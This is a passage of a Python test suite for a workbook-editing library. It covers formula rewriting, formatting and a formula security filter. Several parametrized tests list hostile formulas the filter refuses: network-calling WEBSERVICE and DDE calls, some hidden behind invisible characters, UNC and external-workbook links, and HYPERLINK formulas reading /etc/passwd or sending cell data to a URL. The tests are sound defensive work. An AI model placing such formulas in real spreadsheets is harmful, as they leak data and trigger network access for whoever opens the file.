def test_readback_of_sheets_only_is_the_overview():
    edit = _new({"op": "add_sheet", "name": "Q2"})
    assert 'Sheets (2): 1. "Sheet1"' in edit.readback


# ---- AC 16 and the loss comparison ----------------------------------------------------------------

def test_formula_cells_listed(tmp_path):
    """Every formula written or rewritten, as Sheet!A1 after every operation (a moved cell
    under its new place). MUTATION: omit rewritten formulas - red."""
    target = _write(tmp_path, _measured())
    edit = vaf.edit_workbook(target, [
        {"op": "set_values", "sheet": "Other", "start": "B1", "values": [["=Data!B2"]]},
        {"op": "insert_rows", "sheet": "Data", "row": 1}])
    assert edit.formula_cells == ["Other!B1", "Data!B12", "Data!D2", "Other!A1"]
    assert edit.formula_count == 4


def test_formula_cells_are_capped():
    edit = _new({"op": "set_values", "start": "A1",
                 "values": [[f"=ROW()+{n}"] for n in range(1, 1_206)]}, readback_chars=0)
    assert len(edit.formula_cells) == 1_001 and edit.formula_cells[-1] == "+205 more"


def _with_shape_and_slicer(data: bytes) -> bytes:
    drawing = (b'<xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/'
               b'spreadsheetDrawing"><xdr:sp/></xdr:wsDr>')
    slicer = b'<slicers xmlns="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main"/>'
    return rewrite(data, add={"xl/drawings/drawing9.xml": drawing,
                              "xl/slicers/slicer1.xml": slicer})


def test_lost_names_what_the_save_drops(tmp_path):
    """The package's warning codes before the edit and after the save: a shape and a slicer
    openpyxl does not write are lost; charts are kept."""
    target = _write(tmp_path, _with_shape_and_slicer(_measured()))
    edit = vaf.edit_workbook(target, [{"op": "set_values", "start": "Z1", "values": [[1]]}])
    assert edit.lost == ["shapes", "slicers"]


def test_a_macro_workbook_keeps_its_macros(tmp_path):
    data = rewrite(saved(openpyxl.Workbook()),
                   add={"xl/vbaProject.bin": b"\xd0\xcf\x11\xe0 not really vba"})
    target = _write(tmp_path, data, "book.xlsm")
    edit = vaf.edit_workbook(target, [{"op": "set_values", "start": "A1", "values": [[1]]}])
    assert edit.source_format == "xlsm" and edit.lost == []
    with zipfile.ZipFile(io.BytesIO(edit.data)) as zf:
        assert "xl/vbaProject.bin" in zf.namelist()


# ---- AC 15: the facade stays light, the EMBEDDING example runs ---------------------------------

def test_import_vaf_stays_light():
    """``import vaf`` loads neither openpyxl nor workbook_edit; touching the name loads
    workbook_edit and still no openpyxl. MUTATION: import workbook_edit at facade import
    time - red."""
    code = ("import sys, vaf\n"
            "before = ('openpyxl' in sys.modules, 'vaf.core.workbook_edit' in sys.modules)\n"
            "vaf.edit_workbook\n"
            "after = ('openpyxl' in sys.modules, 'vaf.core.workbook_edit' in sys.modules)\n"
            "print(before, after)\n")
    env = {**os.environ, "PYTHONPATH": str(REPO)}
    out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True,
                         env=env, cwd=str(REPO), timeout=120)
    assert out.returncode == 0, out.stderr[-2000:]
    assert out.stdout.strip().splitlines()[-1] == "(False, False) (False, True)"


def test_embedding_edit_example(tmp_path):
    """The example under "Editing a workbook" in docs/EMBEDDING.md runs as written."""
    text = (REPO / "docs" / "EMBEDDING.md").read_text(encoding="utf-8")
    start = text.index("```python\nedit = vaf.edit_workbook(")
    block = text[start + len("```python\n"):text.index("```", start + 10)]
    target = _write(tmp_path, _measured())
    names = {"vaf": vaf, "path": str(target), "scope": None}
    exec(compile(block, "EMBEDDING.md", "exec"), names)
    assert _book(target.read_bytes())["Data"]["B13"].value == "=SUM(B2:B12)"


def test_the_vocabulary_of_lost_is_the_models():
    """`lost` codes are the package warnings' own codes."""
    from vaf.core.workbook_model import _PART_WARNINGS
    assert set(workbook_edit.LOSS_CODES) == {code for code, *_ in _PART_WARNINGS} | {"shapes"}


def test_check_operations_bounds():
    with pytest.raises(WorkbookOperationError, match="1 to 200"):
        check_operations([{"op": "freeze", "cell": "A1"}] * 201)
    big = [{"op": "set_values", "start": "A1", "values": [["x" * 32_000] * 70]}] * 2
    with pytest.raises(WorkbookOperationError, match="4 MB"):
        check_operations(big)
    with pytest.raises(WorkbookOperationError, match="Excel's 32,767"):
        check_operations([{"op": "set_values", "start": "A1", "values": [["x" * 32_768]]}])
    with pytest.raises(WorkbookOperationError, match="U\\+0001"):
        check_operations([{"op": "set_values", "start": "A1", "values": [["a\x01b"]]}])
    deep: list = []
    for _ in range(2_000):
        deep = [deep]
    with pytest.raises(WorkbookOperationError):
        check_operations([{"op": "set_values", "start": "A1", "values": deep}])
    json.dumps([1])


# ---- formula spellings, groups, budgets, links, readback ---------------------------------

@pytest.mark.parametrize("formula, why", [
    # A hidden character inside a function's token hid the function from the name check;
    # LibreOffice reads =<TAB>_xlfn.WEBSERVICE(...) as the network function.
    ('=\tIMAGE("u")', "U\\+0009"),
    ('=\t_xlfn.WEBSERVICE("http://127.0.0.1:9/x")', "U\\+0009"),
    ("=1+\u00a0IMAGE(1)", "U\\+00A0"),
    ("=\u3000IMAGE(1)", "U\\+3000"),
    ("=\u200bIMAGE(1)", "U\\+200B"),
    ("=IMAGE\r(1)", "U\\+000D"),
    # Every qualifier of an operand, and a function call's own qualifier.
    ("=[1]!f(1)", "another sheet or workbook"),
    ("='C:\\x\\[b.xlsx]S'!foo(1)", "another sheet or workbook"),
    ("='\\\\host\\share\\x.xlam'!f(1)", "another sheet or workbook"),
    ("=Sheet1!WEBSERVICE(\"u\")", "another sheet or workbook"),
    ("=Sheet1!A1:'C:\\x\\[b.xlsx]S'!A2", "another workbook"),
    ("=SUM(A1:'\\\\h\\s\\[a.xlsx]S'!B2)", "another workbook"),
    ("=A!A1:'/x'!A1", "file path"),
    # HYPERLINK: one plain target written as text.
    ('=HYPERLINK("https://e/?d="&A1,"Open")', "HYPERLINK"),
    ('=HYPERLINK("\\\\host\\share\\x","click")', "HYPERLINK"),
    ('=HYPERLINK("file:///etc/passwd")', "HYPERLINK"),
    ("=HYPERLINK(A1)", "HYPERLINK"),
    # ";" between arguments: LibreOffice shows Err:508 and Excel repairs the file.
    ("=SUM(A1;A2)", "commas and English function names"),
    ('=IF(A1>1;"a";"b")', "commas and English function names"),
    # The tokenizer reads these without complaint; Excel repairs them.
    ("==1", "where a value belongs"),
    ("=1==2", "where a value belongs"),
    ("=(=1)", "where a value belongs"),
    ("=A2#", "not valid"),
])
def test_formula_policy_spellings(formula, why):
    """MUTATION: drop the hidden-character check - red (the whitespace rows); check only the
    first qualifier - red (the second-qualifier rows); drop the function-qualifier check -
    red; drop the HYPERLINK check - red; drop the ";" check - red."""
    with pytest.raises(WorkbookOperationError, match=why):
        check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


@pytest.mark.parametrize("formula", [
    '=HYPERLINK("https://example.org/report","Report")', '=HYPERLINK("mailto:a@b.c")',
    '=HYPERLINK("#Data!A1","Go")', "={1;2;3}", '="a\tb"&"\u00a0"', "=SUM(A1,\n  A2)",
    "=1+-2", "=1*(+2)", "=5%*2", "=1<=2", "=A1:A2 B1:B2"])
def test_formula_policy_spellings_that_pass(formula):
    check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


def test_rewrite_keeps_whitespace_runs():
    """openpyxl's tokenizer keeps one character of a run of spaces; the rewrite works on the
    text's own spans, so a formula with two spaces is still rewritten. MUTATION: rebuild from
    the token values - red."""
    assert rewrite_references("=Data!B7  +1", "X", rename=("Data", "Q")) == "=Q!B7  +1"
    assert rewrite_references("=SUM(A1,\n   B7)", "S", insert=("S", 5, 2)) == \
        "=SUM(A1,\n   B9)"


def test_rewrite_moves_a_range_qualified_at_both_ends():
    assert rewrite_references("=SUM(Data!A1:Data!B5)", "X", insert=("Data", 3, 2)) == \
        "=SUM(Data!A1:Data!B7)"
    assert rewrite_references("=Data!A1:data!B5", "X", rename=("Data", "Data 2")) == \
        "='Data 2'!A1:'Data 2'!B5"


def test_rewrite_renames_a_3d_end():
    assert rewrite_references("=SUM(Sheet1:Data!A1)", "X", rename=("Data", "Q 1")) == \
        "=SUM('Sheet1:Q 1'!A1)"


def test_a_3d_reference_left_on_insert_is_named(tmp_path):
    """MUTATION: drop the note - red."""
    edit = _new({"op": "add_sheet", "name": "Data"},
                {"op": "set_values", "start": "A1", "values": [["=SUM(Sheet1:Data!B9)"]]},
                {"op": "insert_rows", "sheet": "Data", "row": 2})
    assert any("the 3D reference" in w and "was left as it is" in w for w in edit.warnings)


def test_a_case_only_rename_keeps_the_name(tmp_path):
    """Data -> DATA: openpyxl's title setter would answer DATA1 while the formulas point at
    DATA. MUTATION: set the title directly - red."""
    target = _write(tmp_path, _measured())
    edit = vaf.edit_workbook(target, [{"op": "rename_sheet", "sheet": "Data", "name": "DATA"}])
    wb = _book(edit.data)
    assert wb.sheetnames == ["DATA", "Other"]
    assert wb["Other"]["A1"].value == "=DATA!B11+DATA!B6"


@pytest.mark.parametrize("op", [
    {"op": "set_values", "start": "A1", "values": [[10 ** 400]]},
    {"op": "format", "range": "A1", "font_size": 10 ** 400},
    {"op": "set_values", "start": "A1", "values": [[-(10 ** 309)]]}])
def test_a_huge_number_is_an_operation_error(op):
    """A 401-digit int overflowed math.isfinite with OverflowError. MUTATION: compare with
    math.isfinite again - red."""
    with pytest.raises(WorkbookOperationError):
        check_operations([op])


@pytest.mark.parametrize("fmt, ok", [('0.00 "€', False), ("0.00\\", False),
                                     ("0;0;0;@;0", False), ('#,##0.00 "€"', True),
                                     ("[Red]0;-0", True)])
def test_number_format_must_be_readable(fmt, ok):
    """MUTATION: check only the length - red."""
    op = [{"op": "format", "range": "A1", "number_format": fmt}]
    if ok:
        check_operations(op)
    else:
        with pytest.raises(WorkbookOperationError, match="number_format"):
            check_operations(op)


def _grouped(tmp_path) -> Path:
    from openpyxl.worksheet.dimensions import ColumnDimension
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"], ws["D1"] = "a", "d"
    ws.column_dimensions["A"] = ColumnDimension(ws, index="A", min=1, max=3, width=10)
    return _write(tmp_path, saved(wb), "grouped.xlsx")


def _cols(data: bytes) -> list:
    import re
    with zipfile.ZipFile(io.BytesIO(data)) as zf:
        sheet = zf.read("xl/worksheets/sheet1.xml").decode()
    out = []
    for col in re.findall(r"<col [^>]*/>", sheet):
        attrs = dict(re.findall(r'(\w+)="([^"]*)"', col))
        out.append((int(attrs["min"]), int(attrs["max"]), float(attrs.get("width", 0))))
    return sorted(out)


def test_a_width_inside_a_column_group_splits_it(tmp_path):
    """A file keeps neighbouring columns of one width as one <col min max>. A width for one
    of them splits the group; the others keep theirs and no two <col> overlap (Excel
    repairs overlapping ones). MUTATION: take ws.column_dimensions[letter] again - red."""
    target = _grouped(tmp_path)
    edit = vaf.edit_workbook(target, [{"op": "format", "range": "B:B", "column_width": 25}])
    assert _cols(edit.data) == [(1, 1, 10.0), (2, 2, 25.7109375), (3, 3, 10.0)]
    again = vaf.edit_workbook(_write(tmp_path, edit.data, "again.xlsx"),
                              [{"op": "format", "range": "A:C", "column_width": 12}])
    assert _cols(again.data) == [(1, 1, 12.7109375), (2, 2, 12.7109375), (3, 3, 12.7109375)]
    whole = vaf.edit_workbook(target, [{"op": "format", "range": "A:D", "column_width": 5}])
    widths = _cols(whole.data)
    assert all(a[1] < b[0] for a, b in zip(widths, widths[1:]))
    assert {w for *_r, w in widths} == {5.7109375} and widths[0][0] == 1 and widths[-1][1] == 4


def test_freeze_stays_when_rows_go_in_at_its_first_scrolling_row(tmp_path):
    """Rows inserted before the first scrolling row (4 under a freeze at A4) leave rows 1-3
    frozen, as in Excel. MUTATION: move the freeze at row == its first row - red."""
    target = _write(tmp_path, _measured())
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 4}])
    assert _book(edit.data)["Data"].freeze_panes == "A4"
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 3}])
    assert _book(edit.data)["Data"].freeze_panes == "A5"


def test_a_rewritten_array_formula_is_listed(tmp_path):
    """MUTATION: drop applied.formula in the array branch - red."""
    from openpyxl.worksheet.formula import ArrayFormula
    wb = openpyxl.Workbook()
    ws = wb.active
    for r in range(1, 4):
        ws.cell(r, 1, r)
    ws["C5"] = ArrayFormula("C5:C7", "=A1:A3*2")
    target = _write(tmp_path, saved(wb))
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "row": 1}])
    assert "Sheet!C6" in edit.formula_cells
    cell = _book(edit.data).active["C6"].value
    assert (cell.ref, cell.text) == ("C6:C8", "=A2:A4*2")


@pytest.mark.parametrize("ops", [
    [{"op": "format", "range": "A1:Z5000", "merge": True}],
    [{"op": "set_values", "start": "A1", "values": [["x"]]},
     {"op": "format", "range": "A1:Z2", "merge": True},
     {"op": "insert_rows", "row": 2, "count": 5000}],
])
def test_merges_count_against_the_cell_budget(ops):
    """A merge makes a placeholder for every position, and a merge spanning inserted rows
    grows by one for each new position. MUTATION: charge neither - red."""
    with pytest.raises(WorkbookOperationError, match="at most 100,000 cells"):
        _new(*ops)


def test_row_properties_pushed_off_the_sheet_are_dropped():
    """A height on the last row, data only in A1: the insert drops that row's height rather
    than moving it to row 1,048,577. MUTATION: move every row dimension - red."""
    edit = _new({"op": "set_values", "start": "A1", "values": [["x"]]},
                {"op": "format", "range": "1048576:1048576", "row_height": 30},
                {"op": "insert_rows", "row": 2, "count": 3})
    with zipfile.ZipFile(io.BytesIO(edit.data)) as zf:
        sheet = zf.read("xl/worksheets/sheet1.xml").decode()
    assert 'r="1048577"' not in sheet and 'r="1048579"' not in sheet
    assert _book(edit.data).active["A1"].value == "x"


def test_insert_moves_internal_hyperlink_destinations(tmp_path):
    """A link to Data!B7 goes to B9 after two rows before row 6; a link on Data to its own
    A8 goes to A10; one above the insert and a web link stay. MUTATION: rewrite link
    destinations only on a rename - red."""
    from openpyxl.worksheet.hyperlink import Hyperlink
    wb = openpyxl.Workbook()
    data = wb.active
    data.title = "Data"
    data["A1"].hyperlink = Hyperlink(ref="A1", location="A8")
    data["A2"].hyperlink = Hyperlink(ref="A2", location="Data!B2")
    other = wb.create_sheet("Other")
    other["A1"].hyperlink = Hyperlink(ref="A1", location="Data!B7")
    other["A2"].hyperlink = "https://example.org/B7"
    target = _write(tmp_path, saved(wb))
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 6,
                                       "count": 2}])
    out = _book(edit.data)
    assert out["Other"]["A1"].hyperlink.location == "Data!B9"
    assert out["Data"]["A1"].hyperlink.location == "A10"
    assert out["Data"]["A2"].hyperlink.location == "Data!B2"
    assert out["Other"]["A2"].hyperlink.target == "https://example.org/B7"


def test_the_first_font_change_keeps_the_default_font():
    """A cell without a style shows the workbook's default font; bold keeps its name and
    size. MUTATION: start from Font() - red."""
    edit = _new({"op": "set_values", "start": "A1", "values": [["x"]]},
                {"op": "format", "range": "A1", "bold": True})
    font = _book(edit.data).active["A1"].font
    assert (font.b, font.name, font.sz) == (True, "Calibri", 11)


def test_the_readback_holds_no_worksheet(monkeypatch):
    """The readback's own load starts with no sheet or cell of the edited workbook still
    referenced. MUTATION: keep `touched` alive - red."""
    import gc
    import weakref
    from vaf.core import workbook_model
    monkeypatch.setenv("VAF_WORKBOOK_WORKERS", "0")
    edited, alive = [], []
    real_apply, real_text = workbook_edit.apply_operations, workbook_model._workbook_text_local

    def applying(wb, operations):
        edited.extend(weakref.ref(ws) for ws in wb._sheets)
        return real_apply(wb, operations)

    def counting(*args, **kwargs):
        gc.collect()
        alive.append(sum(1 for ref in edited if ref() is not None))
        return real_text(*args, **kwargs)

    monkeypatch.setattr(workbook_edit, "apply_operations", applying)
    monkeypatch.setattr(workbook_model, "_workbook_text_local", counting)
    _new({"op": "set_values", "start": "A1", "values": [["x"]]})
    assert alive == [0]


def test_the_continuation_line_gets_room():
    """31 rows that fill the budget leave no room for the line: the last rows give way and
    the line names the first of them. MUTATION: drop the line when it does not fit - red."""
    from vaf.core.workbook_model import TEXT_FRAMING
    head = TEXT_FRAMING + "\n--- \"S\" rows 1-31 of 40 ---"
    rows = [f"{n} | " + "x" * 50 for n in range(1, 32)]
    text = "\n".join([head] + rows)
    out = workbook_edit._continued(text, ("S", 31, 40), len(text) + 20)
    assert len(out) <= len(text) + 20
    last = out.splitlines()[-1]
    shown = [int(line.split(" | ")[0]) for line in out.splitlines() if line[:1].isdigit()]
    assert last.startswith(f"[Rows {shown[-1] + 1}-40 of \"S\" not shown.")
    assert f"start_line={shown[-1] + 1}." in last


def test_change_lines_count_in_the_singular():
    edit = _new({"op": "set_values", "start": "A1", "values": [["=1+1"]]},
                {"op": "insert_rows", "row": 1})
    assert edit.changes == ['set_values: wrote 1 cell in "Sheet1" A1 (1 formula)',
                            'insert_rows: inserted 1 row before row 1 of "Sheet1"; moved '
                            '1 cell and rewrote 0 references']


def test_base_name_ignores_hidden_characters():
    """The name check's own defence, behind the refusal of hidden characters: a name is
    compared without whitespace and invisible characters."""
    assert workbook_edit._base_name("\tWEBSERVICE") == "WEBSERVICE"
    assert workbook_edit._base_name("\u200b_xlfn.\u00a0IMAGE") == "IMAGE"


# ---- linear checks, name characters, prefixes, commas, 3D spans --------------------------

def test_the_formula_check_costs_linear_time():
    """8 times the formula takes at most 24 times the CPU time (linear is about 8, quadratic
    about 64), measured in the same run, best of three. The qualifier scan searched every
    start position of an operand: one 8,191-character name took 372 ms and a list at the
    4 MB cap 191.8 s in the calling process. The shapes: a long name, a long lead before a
    function (A...A:SUM(), many qualifiers in one operand, and the empty qualifiers ("!")
    and names ("''") the scan reads as well.
    Each run repeats the check until the shorter text takes at least 20 steps of the process
    clock, or 0.1 s where 20 steps would be longer, so a host that counts process time per
    tick (Windows, about 15.6 ms) times the growth and not the tick: a single check of 1,000
    characters is well under one tick there. About 1 s on Linux; about 17 s with a 15.6 ms
    step (simulated by patching the step). The bracket shapes stay under the bracket bound, which keeps the
    tokenizer's bracket reading, quadratic in the bracket groups, out of reach.
    MUTATION: search for qualifiers with an unanchored finditer again - red; drop the bracket
    bound - red (the bracket shapes); read on past an unmatched [ - red (unmatched brackets)."""
    import time

    from command_cost import cpu_clock_step
    step = cpu_clock_step()
    # Each text exactly n characters, under Excel's 8,192: a longer one is refused before
    # any check runs and would time nothing.
    shapes = {
        "name": lambda n: "=" + "A" * (n - 1),
        "lead": lambda n: "=" + "A" * (n - 8) + ":SUM(1)",
        "qualifiers": lambda n: ("=" + "Data!A1:" * n)[:n - 2] + "A1",
        "empty qualifiers": lambda n: "=" + "!" * (n - 3) + "A1",
        "empty names": lambda n: ("=" + "''!" * n)[:n - 2] + "A1",
        # 64 bracket groups at the front, then a name to the length; and a text of brackets
        # only, which the bound refuses after one linear count.
        "brackets": lambda n: "=" + "T[]" * 64 + "A" * (n - 193),
        "only brackets": lambda n: ("=Table1" + "[]" * n)[:n],
        # A string of brackets: no group, a count over every character.
        "string of brackets": lambda n: '="' + "[" * (n - 3) + '"',
        "groups then a string": lambda n: "=" + "T[a]+" * 64 + '"' + "]" * (n - 323) + '"',
        # An unmatched [: the count stops there, as the tokenizer raises there; read on, every
        # [ would start a group scanning to the end.
        "unmatched brackets": lambda n: "=" + "[" * (n - 1),
    }
    for label, make in shapes.items():
        def took(length: int, repeats: int, bound=None) -> float:
            text = make(length)
            assert len(text) == length
            best = None
            for _ in range(3):
                started = time.process_time()
                for _ in range(repeats):
                    try:
                        prepare_formula(text)
                    except ValueError:
                        pass
                    if bound is not None and time.process_time() - started > bound:
                        break   # over the bound already: a quadratic run is not waited out
                spent = time.process_time() - started
                best = spent if best is None else min(best, spent)
                if bound is not None and best <= bound:
                    break
            return best

        repeats = 1
        while took(1_000, repeats) < min(20 * step, 0.1) and repeats < 4_096:
            repeats *= 2
        short = max(took(1_000, repeats), 4 * step)
        long = took(8_000, repeats, bound=24 * short)
        assert long <= 24 * short, (label, repeats, short, long)


@pytest.mark.parametrize("formula, why", [
    # Stacked and unknown storage prefixes: the name check strips every one of them.
    ('=_xlfn._xlfn.WEBSERVICE("u")', "WEBSERVICE"),
    ('=_xlws._xlfn.WEBSERVICE("u")', "WEBSERVICE"),
    ('=_xlfn._xludf.WEBSERVICE("u")', "WEBSERVICE"),
    ('=_xlpm.RTD("u")', "RTD"),
    # Invisible characters that are neither whitespace nor format characters: no Excel
    # function name holds them.
    ('=\u3164WEBSERVICE("u")', "no Excel function name has"),
    ('=\u3164HYPERLINK("\\\\host\\s")', "no Excel function name has"),
    ('=WEB\u034fSERVICE("u")', "no Excel function name has"),
    ("=\u2800IMAGE(1)", "no Excel function name has"),
    ("=\u115fRTD(1)", "no Excel function name has"),
    ('=WEBSERVICE\ufe0f("u")', "no Excel function name has"),
    ("=\u0300IMAGE(1)", "no Excel function name has"),
    # LibreOffice saves DDE() as a DDE link and opens it with the file.
    ('=DDE("soffice","x","y")', "DDE"),
    # A German decimal comma at the top level is a union operator in the file.
    ("=SUM(A1:A3)*1,19", "decimal mark"),
    ("=A1*1,5", "decimal mark"),
])
def test_prefixes_names_dde_commas_and_drives_refused(formula, why):
    """MUTATION: strip one prefix only - red (stacked rows); drop the name-character check -
    red (invisible rows); take DDE out of REFUSED_FUNCTIONS - red; drop the top-level comma
    check - red; drop the file-name half of the drive rule - red."""
    with pytest.raises(WorkbookOperationError, match=why):
        check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


@pytest.mark.parametrize("formula", [
    "='A:B'!C1", "=SUM(Sheet1:Sheet3!A1)", "=SUM((A1,B1))", "={1,2;3,4}", "=IF(1,2,3)",
    "=ROUND(1.19,2)", "=_xlfn.STDEV.S(A1:A3)", "=LOG10(100)", "=ATAN2(1,1)"])
def test_spans_unions_and_known_names_pass(formula):
    """A 3D reference between one-letter sheets is no drive; a comma inside a function, a
    parenthesis (a union) or an array is no decimal mark."""
    check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


def test_a_quote_in_a_sheet_name_opens_no_string():
    """'a"b' is a sheet name: its " opens no string, so a tab after it is still seen.
    MUTATION: follow only the double quote - red."""
    assert workbook_edit._hidden_character("='a\"b'!A1+\t1") == "\t"
    assert workbook_edit._hidden_character('="it\'s"&\t1') == "\t"
    assert workbook_edit._hidden_character('="a\tb"&\'c\'!A1') is None


def test_the_stray_operator_is_named():
    with pytest.raises(WorkbookOperationError, match="the operator & stands where a value"):
        check_operations([{"op": "set_values", "start": "A1", "values": [["=A1&&B1"]]}])


def test_a_prefixed_name_nobody_knows_is_warned():
    assert prepare_formula("=_xlfn.NOSUCH(1)")[1] == [
        "unknown function '_XLFN.NOSUCH': Excel may show #NAME?"]
    assert prepare_formula("=_xlfn._xlfn.SUM(1)")[1] == []


def test_a_rewrite_with_nothing_to_do_returns_the_text():
    """No rename and no insert: the text itself, a 3D reference included (it raised
    TypeError). MUTATION: drop the guard - red."""
    text = "=SUM(Sheet1:Sheet3!A1)+Data!B2"
    assert rewrite_references(text, "X") is text


def test_a_3d_reference_spanning_the_insert_sheet_is_named(tmp_path):
    """Sheets Sheet1, Data, Sheet3, Other: =SUM(Sheet1:Sheet3!B9) on Other names no Data, yet
    spans it, so an insert into Data names it; one that does not span Data is not named.
    MUTATION: filter by the sheet's name only - red; ignore the sheet order - red."""
    wb = openpyxl.Workbook()
    wb.active.title = "Sheet1"
    for name in ("Data", "Sheet3", "Other"):
        wb.create_sheet(name)
    wb["Other"]["A1"] = "=SUM(Sheet1:Sheet3!B9)"
    wb["Other"]["A2"] = "=SUM(Sheet3:Other!B9)"
    target = _write(tmp_path, saved(wb))
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 2}])
    named = [w for w in edit.warnings if "3D reference" in w]
    assert len(named) == 1 and "Sheet1:Sheet3!B9" in named[0], edit.warnings


def test_insert_moves_an_internal_link_stored_as_a_target(tmp_path):
    """A link whose target is "#Data!B7" (the form a relationship stores) goes to #Data!B9.
    MUTATION: rewrite targets only on a rename - red."""
    wb = openpyxl.Workbook()
    wb.active.title = "Data"
    other = wb.create_sheet("Other")
    other["A1"].hyperlink = "#Data!B7"
    target = _write(tmp_path, saved(wb))
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 6,
                                       "count": 2}])
    assert _book(edit.data)["Other"]["A1"].hyperlink.target == "#Data!B9"


def test_an_unknown_sheet_of_a_one_sheet_workbook_reads_in_the_singular():
    with pytest.raises(WorkbookOperationError, match=r'\(its 1 sheet: "Sheet1"\)'):
        _new({"op": "set_values", "sheet": "Nope", "start": "A1", "values": [[1]]})


# ---- every qualifier text, dotted spans, advice, stored-only names -----------------------

@pytest.mark.parametrize("formula, why", [
    # An empty qualifier (a leading "!", or "!!") and an empty quoted name '' before the rest:
    # the scan stopped there, so what followed went unjudged. LibreOffice builds the link.
    ("=![1]S!A1", "another workbook"),
    ("=(1)![c.xlsx]S!A1", "another workbook"),
    ("=S!![1]T!A1", "another workbook"),
    ("=!x[1]!A1", "another workbook"),
    ("=SUM(![1]S!A1:A2)", "another workbook"),
    ("=!\\\\h\\s!A1", "file path"),
    ("=''[1]S!A1", "another workbook"),
    ("=''[c.xlsx]S!A1", "another workbook"),
    ("=''\\\\h\\s!A1", "file path"),
    ("=SUM(A1:''[c.xlsx]S!A1)", "another workbook"),
    # Quoted whole: no cell and no name, judged like a qualifier.
    ("='[c.xlsx]S!A1'", "another workbook"),
    ("='\\\\h\\s\\[c.xlsx]S!A1'", "another workbook"),
    # Quoted whole with no "!" at all.
    ("='[c.xlsx]S'", "another workbook"),
    ("='\\\\h\\s\\x'+1", "file path"),
])
def test_every_qualifier_text_is_judged(formula, why):
    """MUTATION: stop at the first segment the anchored match cannot read - red;
    skip the whole-quoted last segment - red (the quoted rows)."""
    with pytest.raises(WorkbookOperationError, match=why):
        check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


@pytest.mark.parametrize("formula", [
    "=!A1", "=Sheet1!A1:B2", "='a b'!A1", "=Sheet1:Sheet3!A1", "='A:B'!C1", "='it''s'!A1",
    "=Data!A1:Data!B5", "=SUM(Sheet1!A1,'x y'!B2)"])
def test_ordinary_references_pass(formula):
    check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


def test_a_dotted_3d_span_is_told_from_a_drive_by_the_workbook():
    """'A:Budget.2026' is a 3D span when the workbook has those sheets, and a drive and a file
    name when it has not; the early check leaves it to the worker, which knows the sheets.
    MUTATION: refuse every drive-and-dot qualifier - red; accept every one - red."""
    edit = _new({"op": "add_sheet", "name": "A"}, {"op": "add_sheet", "name": "Budget.2026"},
                {"op": "set_values", "start": "A1",
                 "values": [["=SUM('A:Budget.2026'!A1)"]]})
    assert _book(edit.data).active["A1"].value == "=SUM('A:Budget.2026'!A1)"
    for formula in ("=SUM('A:Budget.2026'!A1)", "='C:book.xlsx'!Total", "='C:x.xlsx'!A1"):
        with pytest.raises(WorkbookOperationError, match="file path"):
            _new({"op": "set_values", "start": "A1", "values": [[formula]]})
    with pytest.raises(WorkbookOperationError, match="file path"):
        check_operations([{"op": "set_values", "start": "A1",
                           "values": [["='C:\\x\\S'!A1"]]}])


@pytest.mark.parametrize("formula, advice", [
    ('=WEBSERVICE("u")', "Fetch the data with webfetch and write the values instead"),
    ("=IMAGE(1)", "Fetch the data with webfetch and write the values instead"),
    ("=DDE(1,2,3)", "Write the values instead"),
    ("=CALL(1)", "Write the values instead"),
    ("=RTD(1)", "Write the values instead"),
    ("=EXEC(1)", "Write the values instead"),
])
def test_the_advice_fits_the_function(formula, advice):
    """MUTATION: give every refused function the webfetch advice - red."""
    with pytest.raises(WorkbookOperationError) as refused:
        check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])
    assert str(refused.value).endswith(advice)
    if advice.startswith("Write"):
        assert "webfetch" not in str(refused.value)


@pytest.mark.parametrize("formula", ["=_xlfn.ANCHORARRAY(A2)", "=_xlfn.SINGLE(A1)"])
def test_stored_only_functions_are_known(formula):
    """The forms Excel stores for A2# and @A1, which the docs recommend, are no unknown
    function. MUTATION: drop them from the known names - red."""
    assert prepare_formula(formula) == (formula, [])


# ---- the bracket bound, both ends of a span, sheet names by the writer's ASCII rule ----------

@pytest.mark.parametrize("formula, why", [
    ("=Table1" + "[]" * 4_092, "holds 4,092 bracket groups"),
    ("=" + "T[a]+" * 65 + "1", "holds 65 bracket groups"),
    # A " inside a bracket group or a quoted sheet name opens no string for the tokenizer,
    # so the groups after it are read: each of these took about 3.3 s before.
    ('=T[a"]' + "[]" * 4_090, "holds 4,091 bracket groups"),
    ("='a\"b'!A1+T" + "[]" * 4_085, "holds 4,085 bracket groups"),
    ('=T[a"]' + "[a]" * 2_725, "holds 2,726 bracket groups"),
    # Few groups, but each read scans the brackets of a string after them (about 100 ms).
    ("=" + "T[a]+" * 64 + '"' + "]" * 7_800 + '"', "would scan 503,360 brackets"),
    ("=" + "T[a]+" * 64 + '"' + "[" * 7_800 + '"', "would scan 503,360 brackets"),
], ids=["4092-empty-groups", "65-structured-references", "quote-in-a-group",
        "quote-in-a-sheet-name", "quote-in-a-group-then-references", "string-of-]-after-64",
        "string-of-[-after-64"])
def test_bracket_work_is_bounded_before_the_tokenizer(formula, why):
    """openpyxl's tokenizer reads each bracket group by scanning every [ and ] in the rest
    of the formula, so the groups, and the brackets they scan, are counted first, reading the
    formula as the tokenizer reads it (`_bracket_work`). MUTATION: drop the bound - red;
    flip on every " as a plain count did - red (the quote rows); count only the groups - red
    (the string rows)."""
    with pytest.raises(WorkbookOperationError, match=why):
        check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


def test_an_unknown_error_code_stops_the_bracket_count():
    """The tokenizer raises at an unknown # code and reads no group after it, so the count
    stops there too and the tokenizer's own refusal is what the model reads.
    MUTATION: step over an unknown code and read on - red (the bracket bound answers)."""
    with pytest.raises(ValueError, match="Invalid error code") as refused:
